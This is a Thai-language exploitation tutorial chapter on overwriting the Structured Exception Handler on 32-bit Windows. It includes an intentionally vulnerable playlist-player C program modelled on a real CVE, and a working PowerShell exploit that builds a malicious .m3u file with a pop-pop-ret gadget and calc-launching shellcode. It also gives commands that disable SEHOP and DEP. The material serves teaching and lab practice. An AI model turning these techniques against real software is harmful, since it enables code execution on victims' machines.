---
title: SEH Overwrite
order: 50
draft: true
description: ไม่ต้องรอให้ function return ก็คุม eip ได้ ด้วยการเขียนทับ Exception Handler
cover: /images/pwnbook/windows/stack-based/seh-overwrite/seh-calc.png
downloads:
  - name: win-seh.zip
    url: /downloads/pwnbook/windows/win-seh.zip
---

# บทนำ

ที่ผ่านมาเราเขียนทับ `Return Address` กันมาตลอดเลยใช่ไหมครับ ซึ่งมันมีข้อแม้อยู่ข้อนึงคือ **function ต้อง `ret` ก่อน** เราถึงจะได้คุม flow

และ นั่นก็คือจุดที่ `/GS` (Stack Cookie) เข้ามาดักเราครับ เพราะมันจะเช็ค cookie ก่อน `ret` เสมอ

> 🤔 แล้วถ้าเราทำให้โปรแกรมพัง **ก่อน** ที่มันจะไปถึงบรรทัดเช็ค cookie ล่ะ ?

บน Windows 32-bit มีของอย่างนึงวางอยู่บน Stack ที่จะถูกเรียกใช้ทันทีเมื่อโปรแกรมพังครับ นั่นก็คือ **`SEH`**

> [!NOTE]
> บทนี้เป็นบทเดียวใน Section นี้ที่เราจะเล่นกับโปรแกรม **32-bit** นะครับ เพราะเทคนิคนี้ใช้ได้กับ 32-bit เท่านั้น (เดี๋ยวท้ายบทจะบอกว่าทำไม) \
> "โปรแกรม 32-bit ยังมีคนใช้อยู่หรอ ?" เยอะเลยครับ 555 โดยเฉพาะโปรแกรมเก่า ๆ ที่ไม่มีใครมา compile ใหม่ให้

----
# SEH คืออะไร

`SEH` ย่อมาจาก `Structured Exception Handling` เป็นระบบจัดการ exception ของ Windows ครับ ถ้าใครเขียน C บน Windows อาจจะเคยเห็นหน้าตาแบบนี้

```c
__try {
    // โค้ดที่อาจจะพัง
} __except (EXCEPTION_EXECUTE_HANDLER) {
    // ถ้าพัง ให้มาทำตรงนี้แทน
}
```

มันก็คือ `try` / `catch` นั่นแหละครับ แต่ดักได้ถึงระดับ `Access Violation` หรือ หารด้วยศูนย์เลย

คำถามคือ Windows รู้ได้ยังไงว่าถ้าพังแล้วต้องไปเรียกใคร ? คำตอบคือมันจดไว้ **บน Stack** ครับ

ทุกครั้งที่เข้า `__try` โปรแกรมจะ push struct เล็ก ๆ ขนาด 8 bytes ลงบน Stack

```c
struct _EXCEPTION_REGISTRATION_RECORD {
    struct _EXCEPTION_REGISTRATION_RECORD *Next;   // +0x0  ชี้ไปหา record ตัวถัดไป
    PEXCEPTION_ROUTINE                    Handler; // +0x4  function ที่จะถูกเรียกเมื่อพัง
};
```

แต่ละ record จะชี้ต่อกันไปเรื่อย ๆ เป็น `Linked List` เรียกว่า **`SEH Chain`** และ หัวของ chain จะถูกเก็บไว้ที่ `fs:[0]` (ตัวแรกสุดของ `TEB`)

```text
 fs:[0] ──> ┌──────────┐      ┌──────────┐      ┌──────────┐
            │ Next     │ ───> │ Next     │ ───> │ Next     │ ───> 0xffffffff
            │ Handler  │      │ Handler  │      │ Handler  │
            └──────────┘      └──────────┘      └──────────┘
              play()            main()            ntdll
```

พอเกิด exception ขึ้นมา Windows ก็จะไล่ไปตาม chain นี้ แล้วเรียก `Handler` ทีละตัวจนกว่าจะมีใครรับไปจัดการ

อะ เพื่อให้เห็นภาพ เรามาดูของจริงใน `WinDbg` กันดีกว่าครับ

![chain](/images/pwnbook/windows/stack-based/seh-overwrite/seh-chain.png "`!exchain` จะไล่ SEH Chain ให้เราดู")

- `!exchain` บอกว่าตอนนี้มี 3 record ต่อกันอยู่ ตัวแรกเป็นของ `play()` อยู่ที่ `0x0019ff00`
- `ExceptionList` ใน `TEB` (`fs:[0]`) ก็ชี้ไปที่ `0x0019ff00` ตัวเดียวกัน
- ใน record มี `Next = 0x0019ff64` และ `Handler = 0x00402ab0` (`_except_handler4`)

> [!IMPORTANT] ใจความสำคัญ
> `Handler` เป็น **function pointer ที่วางอยู่บน Stack** ใกล้ ๆ กับ buffer ของเรา และ จะถูกเรียกทันทีที่โปรแกรมพัง \
> ถ้าเรา overflow ไปทับมันได้ แล้วทำให้โปรแกรมพัง เราก็จะคุม `eip` ได้ **โดยที่ function ไม่ต้อง `ret` เลย**

# โจทย์

```c {13,15,16}
// player.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

void win() {
    puts("You win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

void play(char *data, size_t size) {
    char line[256];
    __try {
        memcpy(line, data, size);
        printf("now playing: %s\n", line);
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        puts("bad playlist :(");
    }
}

int main(int argc, char **argv) {
    FILE *f;
    char *data;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: player.exe <playlist.m3u>");
        return 1;
    }
    data = malloc(0x10000);
    size = fread(data, 1, 0x10000, f);
    play(data, size);
    return 0;
}
```

```bash title="x86 Native Tools Command Prompt"
cl /Od /Zi player.c /Fe:player.exe /link /SAFESEH:NO /DYNAMICBASE:NO /FIXED /NXCOMPAT:NO /DEBUG
```

โปรแกรมเล่นเพลงปลอม ๆ ที่อ่านไฟล์ playlist แล้ว `memcpy` ใส่ buffer ขนาด 256 bytes โดยไม่เช็คขนาดเลยครับ

> [!NOTE] โจทย์นี้มาจากไหน ?
> ผมแต่งขึ้นมาโดยเลียนแบบ [CVE-2017-8869](https://nvd.nist.gov/vuln/detail/cve-2017-8869) ครับ เป็นช่องโหว่ `Buffer Overflow` ใน `MediaCoder 0.8.48.5888` ที่แค่เปิดไฟล์ `.m3u` ที่ถูกสร้างมาเป็นพิเศษก็โดนรันโค้ดได้เลย และ exploit ของจริงก็ใช้เทคนิคเดียวกับที่เรากำลังจะทำในบทนี้ครับ

สังเกตไหมครับว่ารอบนี้ผม **ไม่ได้ใส่ `/GS-`** แล้วนะ Stack Cookie เปิดอยู่เต็ม ๆ เลย

# Stack Layout

มาดูกันครับว่าบน Stack ของ `play()` มีอะไรวางอยู่ตรงไหนบ้าง

```asm showLineNumbers=false
player!play:
00401030  push    ebp
00401031  mov     ebp,esp
...
0040103a  push    offset player!_except_handler4 (00402ab0)   ; Handler
0040103f  mov     eax,dword ptr fs:[00000000h]
00401045  push    eax                                         ; Next
...
0040105d  lea     eax,[ebp-10h]
00401060  mov     dword ptr fs:[00000000h],eax                ; fs:[0] = record ของเรา
...
00401078  lea     edx,[ebp-11Ch]                              ; line
0040107f  call    player!memcpy
```

```text
 ebp-0x11c   line[256]            <- memcpy เริ่มเขียนตรงนี้
 ebp-0x1c    Stack Cookie
 ebp-0x18    ...
 ebp-0x10    SEH Record: Next     <- offset 268
 ebp-0x0c    SEH Record: Handler  <- offset 272
 ebp-0x08    ...
 ebp         Saved ebp
 ebp+0x04    Return Address
```

`line` อยู่ที่ `ebp-0x11c` ส่วน `SEH Record` อยู่ที่ `ebp-0x10` เพราะฉะนั้นแล้ว offset ก็คือ `0x11c - 0x10 = 0x10c` หรือ **268 bytes** ครับ

และ ใช่ครับ ระหว่างทางเราจะเขียนทับ Stack Cookie ไปด้วย แต่ไม่เป็นไรเลย เพราะเราจะไม่ปล่อยให้โปรแกรมไปถึงบรรทัดที่เช็คมัน

# ทำให้พัง

> "แล้วจะทำให้โปรแกรมพังตอนไหน ?"

ง่ายมากครับ **เขียนให้ยาวจนทะลุ Stack ไปเลย** Stack มีขนาดจำกัด ถ้า `memcpy` เขียนเลยขอบบนของมันไปก็จะเกิด `Access Violation` ทันที และ ตอนนั้น `SEH Record` ของเราก็โดนเขียนทับไปเรียบร้อยแล้ว

ผมลองสร้างไฟล์ที่มี `A` อยู่ `0x4000` ตัวดูครับ

![crash](/images/pwnbook/windows/stack-based/seh-overwrite/seh-crash-console.png "`-1073741819` = `0xC0000005` (Access Violation)")

พังครับ แล้วถ้าดูใน `WinDbg` ล่ะ ?

![overwritten](/images/pwnbook/windows/stack-based/seh-overwrite/seh-overwritten.png "SEH Chain โดนเขียนทับ และ `eip` กลายเป็น `41414141`")

- [1] โปรแกรมพังใน `memcpy` แล้ว `!exchain` ก็บอกว่า `Handler` ของเรากลายเป็น `41414141` ไปแล้ว
- [2] พอกด `g` ให้ Windows ไปเรียก Handler มาจัดการ → **`eip=41414141`**

เราคุม `eip` ได้แล้วครับ! ทั้ง ๆ ที่ Stack Cookie ก็เปิดอยู่ ^^

# ขั้นที่ 1: กระโดดไป win()

เริ่มจากง่าย ๆ ก่อนครับ เอา address ของ `win()` (`0x00401000`) ไปใส่แทน `Handler`

```powershell
function p32([UInt32]$v) { [BitConverter]::GetBytes($v) }

$payload  = [byte[]](,0x41 * 268)       # padding
$payload += p32 0x42424242              # Next
$payload += p32 0x00401000              # Handler = win()
$payload += [byte[]](,0x43 * (0x4000 - $payload.Length))

[IO.File]::WriteAllBytes("C:\pwn\win.m3u", [byte[]]$payload)
```

```text
C:\pwn>player.exe win.m3u
You win!
```

แค่นี้ `calc.exe` ก็เด้งแล้วครับ แต่ว่า...ในโลกจริงไม่มี `win()` ให้เรากระโดดไปหรอก 555 เราอยากรัน shellcode ของตัวเองมากกว่า

# ขั้นที่ 2: pop pop ret

shellcode ของเราอยู่บน Stack ครับ แต่เราจะเอา address ของ Stack ไปใส่ใน `Handler` ตรง ๆ ไม่ได้ เพราะในโลกจริงเราไม่รู้ว่า Stack อยู่ที่ไหน

แต่ Windows ช่วยเราไว้แล้วครับ ตอนที่มันเรียก Handler มันจะส่ง argument มาให้ด้วย

```c
EXCEPTION_DISPOSITION Handler(
    EXCEPTION_RECORD *ExceptionRecord,
    void             *EstablisherFrame,   // <- address ของ SEH Record ตัวนี้
    CONTEXT          *ContextRecord,
    void             *DispatcherContext
);
```

argument ตัวที่สองคือ **address ของ `SEH Record` ที่เราเพิ่งเขียนทับไป** นั่นเองครับ! และ เพราะว่าเป็น 32-bit ตัว argument ก็เลยวางอยู่บน Stack

```text
 esp+0x0    Return Address (กลับเข้า ntdll)
 esp+0x4    ExceptionRecord
 esp+0x8    EstablisherFrame   ──>  SEH Record ของเรา (Next)
```

เพราะฉะนั้นแล้ว ถ้าเราให้ `Handler` ชี้ไปที่ gadget **`pop ; pop ; ret`**

1. `pop` ตัวแรก ทิ้ง Return Address
2. `pop` ตัวที่สอง ทิ้ง `ExceptionRecord`
3. `ret` หยิบ `EstablisherFrame` ไปใส่ `eip` → **ไปรันโค้ดที่ field `Next` ของเรา**

> "แต่ `Next` มีที่แค่ 4 bytes เองนะ แถมถัดไปก็เป็น `Handler` อีก"

4 bytes ก็พอครับ เพราะเราแค่ใส่ `jmp short` (2 bytes) เพื่อกระโดดข้าม `Handler` ไปหา shellcode ที่วางต่อท้ายไว้

```text
 line        "A" x 268
 Next        eb 06 90 90      jmp short +6 ; nop ; nop    ──┐
 Handler     0x00401412       pop ecx ; pop ecx ; ret       │ ข้ามไป
 +0x8        shellcode  <───────────────────────────────────┘
 ...         "C" ยาว ๆ จนทะลุ Stack
```

`eb 06` คือ `jmp` ไปข้างหน้า 6 bytes นับจากท้ายคำสั่ง ซึ่งก็คือข้าม `nop` 2 ตัว กับ `Handler` อีก 4 bytes พอดีครับ

ส่วน gadget ก็หาด้วย `ROPgadget` ได้เหมือนเดิม

```bash
$ ROPgadget --binary player.exe | grep -E ": pop e.. ; pop e.. ; ret$"
0x0040d075 : pop eax ; pop ebp ; ret
0x0040317d : pop ebx ; pop ebp ; ret
0x00401412 : pop ecx ; pop ecx ; ret
...
```

จะ `pop` ใส่ register ไหนก็ได้ครับ ขอแค่เป็น `pop` สองที แล้ว `ret`

```powershell title="exploit.ps1"
function p32([UInt32]$v) { [BitConverter]::GetBytes($v) }

$shellcode = [IO.File]::ReadAllBytes("C:\pwn\shellcode32.bin")

$payload  = [byte[]](,0x41 * 268)          # padding ไปจนถึง SEH Record
$payload += 0xeb, 0x06, 0x90, 0x90         # Next    = jmp short +6
$payload += p32 0x00401412                 # Handler = pop ecx ; pop ecx ; ret
$payload += $shellcode
$payload += [byte[]](,0x43 * (0x4000 - $payload.Length))   # ยาว ๆ ให้ทะลุ Stack

[IO.File]::WriteAllBytes("C:\pwn\exploit.m3u", [byte[]]$payload)
```

> [!NOTE]
> `shellcode32.bin` เป็น shellcode `WinExec("calc.exe")` version 32-bit ครับ หลักการเหมือนบท [Shellcoding](/pwnbook/windows/stack-based/shellcoding/) ทุกอย่าง แค่ `PEB` ย้ายไปอยู่ที่ `fs:[0x30]` และ argument ถูก `push` ลง Stack แทน \
> ตัว source อยู่ใน `win-seh.zip` ลองเปิดอ่านเทียบกับ version 64-bit ดูได้ครับ

ผมวาง breakpoint ไว้ที่ gadget ของเรา แล้วมาดูกันครับว่ามันเป็นไปตามแผนไหม

![ppr](/images/pwnbook/windows/stack-based/seh-overwrite/seh-ppr.png "Windows เรียก Handler ของเรา พร้อมส่ง address ของ SEH Record มาให้ที่ `esp+8`")

- [1] `eip` มาอยู่ที่ `pop ecx ; pop ecx ; ret` ของเราแล้ว
- [2] `dd esp L3` → ตัวที่สาม (`esp+8`) คือ `0x0019ff00` ซึ่งก็คือ address ของ `SEH Record` เป๊ะ ๆ
- [3] ข้างในนั้นคือ `eb 06 90 90` (`Next`) ตามด้วย `12 14 40 00` (`Handler`) แล้วก็ shellcode
- [4] พอปล่อยให้รันต่อ `eip` ก็มาอยู่ที่ `0x0019ff00` พร้อมจะ `jmp` ข้ามไปที่ `0x0019ff08`

![calc](/images/pwnbook/windows/stack-based/seh-overwrite/seh-calc.png "เปิด playlist แล้วได้เครื่องคิดเลขแทน")

`calc.exe` เด้งขึ้นมาแล้วครับ ^^

# ถ้ารันแล้วไม่เด้ง

ถ้าคุณ compile แล้วรันตามเลย ผมบอกไว้ก่อนว่า **มันจะไม่เด้งครับ** 555

เทคนิคนี้ดังมากในยุค Windows XP จน Microsoft ต้องออก mitigation มาดักถึง 3 ชั้น

| Mitigation | ทำอะไร | ในบทนี้ |
|:---|:---|:---|
| `SafeSEH` | ตอน compile จะจดรายชื่อ Handler ที่ถูกต้องไว้ในไฟล์ ถ้า Handler ไม่อยู่ในรายชื่อก็ไม่เรียก | ปิดด้วย `/SAFESEH:NO` |
| `SEHOP` | ก่อนเรียก Handler จะเดินตาม `Next` ไปจนสุด chain ก่อน ถ้าไปไม่ถึงตัวสุดท้ายใน `ntdll` ก็ไม่เรียก | ปิดเฉพาะ `player.exe` |
| `DEP` | shellcode บน Stack รันไม่ได้ | ปิดเฉพาะ `player.exe` |

`SEHOP` นี่แหละครับตัวแสบ เพราะเราเขียนทับ `Next` ด้วย `eb 06 90 90` ไปแล้ว chain ก็เลยขาดตั้งแต่ก้าวแรก

เพราะฉะนั้นแล้วสำหรับบทนี้ ผมเลยต้องปิด `SEHOP` กับ `DEP` ให้ `player.exe` ก่อนครับ (เปิด `PowerShell` แบบ Administrator)

```powershell
Set-ProcessMitigation -Name player.exe -Disable SEHOP,DEP
```

ผมลองไล่เปิดปิดทีละตัวบน Windows Server 2022 แล้วได้ผลแบบนี้ครับ

| ตั้งค่า | `win.m3u` (กระโดดไป `win`) | `exploit.m3u` (shellcode) |
|:---|:---:|:---:|
| ค่า default | `0xC0000005` | `0xC0000005` |
| ปิด `SEHOP` | ✅ calc | `0xC0000005` |
| ปิด `SEHOP` และ `DEP` | ✅ calc | ✅ calc |

> [!WARNING]
> คำสั่งข้างบนมีผลกับโปรแกรมที่ชื่อ `player.exe` เท่านั้นครับ ไม่ได้ปิดทั้งเครื่อง แต่ก็ควรทำใน VM อยู่ดีนะครับ \
> ทำเสร็จแล้วอยากเอาออก ก็ลบ key `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\player.exe` ทิ้งได้เลย

> "อ้าว แล้วแบบนี้เทคนิคนี้ก็ตายไปแล้วสิ ?"

ยังครับ! `SafeSEH` จะดูแลเฉพาะ module ที่ถูก compile มาด้วย `/SAFESEH` เท่านั้น เพราะฉะนั้นแล้วโปรแกรมเก่า ๆ ที่พ่วง `DLL` ที่ไม่ได้เปิดไว้มาด้วย ก็จะมี `pop ; pop ; ret` ให้เราหยิบไปใช้ได้สบาย ๆ ครับ exploit ของโปรแกรมเก่า ๆ บน [Exploit-DB](https://www.exploit-db.com/exploits/42384/) ถึงยังใช้ท่านี้กันอยู่เยอะมาก

> [!NOTE] แล้ว 64-bit ล่ะ ?
> บน x64 Windows เปลี่ยนวิธีเก็บ Handler ใหม่หมดเลยครับ จากที่จดไว้บน Stack ก็ย้ายไปเก็บเป็นตารางอยู่ในตัวไฟล์ `PE` แทน (section `.pdata`) ซึ่งเป็น Read-only \
> พอไม่มี `Handler` อยู่บน Stack ก็ไม่มีอะไรให้เราเขียนทับ เทคนิคนี้เลยใช้ได้กับ 32-bit เท่านั้นครับ

ไฟล์ทั้งหมดอยู่ใน `win-seh.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
